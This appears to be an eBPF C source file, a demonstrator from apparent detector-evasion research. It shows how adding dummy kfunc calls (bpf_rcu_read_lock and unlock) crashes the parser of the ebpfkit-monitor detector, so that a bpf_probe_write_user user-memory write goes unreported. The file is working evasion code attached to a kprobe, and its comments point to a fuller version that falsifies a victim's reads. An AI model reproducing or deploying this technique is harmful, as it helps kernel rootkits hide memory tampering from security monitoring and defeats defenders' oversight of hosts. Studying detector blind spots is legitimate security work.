// combo.bpf.c — evade the helper-based detector WITHOUT dropping the flagged write.
//
// Idea B (parser-poison): the attack still uses bpf_probe_write_user (helper 36) to
// do the real work — we do NOT try to replace it (no kfunc provides an arbitrary
// user-memory write; Idea A fails the same wall as everything else). Instead we add
// a throwaway kfunc call. kfunc externs introduce a `.ksyms` section that the
// detector's 2021-era ebpf-go parser cannot handle, so `ebpfkit-monitor` aborts on
// parse and never reports the bpf_probe_write_user sitting right next to it.
//
// This demonstrator proves verifier-acceptance + detector-miss with the flagged
// helper present. It does NOT itself falsify a victim read (it writes a scratch
// global) — the end-to-end functional version is falsify.bpf.c + a kfunc run
// through ../harness/. Build needs -I/usr/include/x86_64-linux-gnu.

#include <linux/bpf.h>
#include <bpf/bpf_helpers.h>

char LICENSE[] SEC("license") = "GPL";

extern void bpf_rcu_read_lock(void) __ksym;      /* parser-poison kfunc */
extern void bpf_rcu_read_unlock(void) __ksym;

static long (*pwu)(void *, const void *, unsigned int) = (void *)36;  /* bpf_probe_write_user */
char fake[8];

SEC("kprobe/do_nanosleep")
int probe(void *ctx)
{
    bpf_rcu_read_lock();
    pwu(fake, fake, sizeof(fake));   /* the REAL flagged write (helper 36) */
    bpf_rcu_read_unlock();
    return 0;
}
